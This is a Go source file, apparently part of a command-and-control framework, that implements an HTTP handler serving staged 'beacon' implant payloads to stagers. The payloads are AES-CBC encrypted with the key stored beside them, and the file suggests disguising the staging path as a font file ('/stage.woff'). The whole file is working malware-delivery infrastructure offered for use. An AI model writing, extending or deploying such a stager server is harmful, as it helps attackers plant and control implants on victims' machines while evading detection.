package server

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"fmt"
	"net/http"
)

// StagerConfig holds configuration for staged payload delivery.
type StagerConfig struct {
	URI        string // URI for staging (e.g., "/stage.woff")
	ProfileKey []byte // AES key for encrypting the stage
}

// StagedHandler serves staged payloads (the full beacon) to stagers.
type StagedHandler struct {
	profiles map[string][]byte // profile name → encrypted beacon payload
	uri      string
}

// NewStagedHandler creates a new staged payload handler.
func NewStagedHandler(uri string) *StagedHandler {
	return &StagedHandler{
		profiles: make(map[string][]byte),
		uri:      uri,
	}
}

// RegisterProfile registers a beacon payload for a named profile.
// The payload is encrypted with AES-CBC-128 before storage.
func (sh *StagedHandler) RegisterProfile(name string, payload []byte) error {
	// Generate random 16-byte key
	key := make([]byte, 16)
	rand.Read(key)

	// Encrypt with AES-CBC
	block, err := aes.NewCipher(key)
	if err != nil {
		return fmt.Errorf("AES cipher: %w", err)
	}

	// Pad to block size
	padLen := aes.BlockSize - (len(payload) % aes.BlockSize)
	padded := make([]byte, len(payload)+padLen)
	copy(padded, payload)
	for i := len(payload); i < len(padded); i++ {
		padded[i] = byte(padLen)
	}

	// Encrypt
	iv := make([]byte, aes.BlockSize)
	rand.Read(iv)
	encrypted := make([]byte, len(padded))
	mode := cipher.NewCBCEncrypter(block, iv)
	mode.CryptBlocks(encrypted, padded)

	// Store: [16B key][16B iv][encrypted payload]
	stage := make([]byte, 0, 32+len(encrypted))
	stage = append(stage, key...)
	stage = append(stage, iv...)
	stage = append(stage, encrypted...)

	sh.profiles[name] = stage
	return nil
}

// ServeHTTP implements http.Handler for staged payload delivery.
func (sh *StagedHandler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != sh.uri {
		w.WriteHeader(http.StatusNotFound)
		return
	}

	// Get profile name from query parameter
	profile := r.URL.Query().Get("profile")
	if profile == "" {
		profile = "default"
	}

	stage, ok := sh.profiles[profile]
	if !ok {
		w.WriteHeader(http.StatusNotFound)
		return
	}

	// Serve the encrypted stage
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Length", fmt.Sprintf("%d", len(stage)))
	w.Write(stage)
}
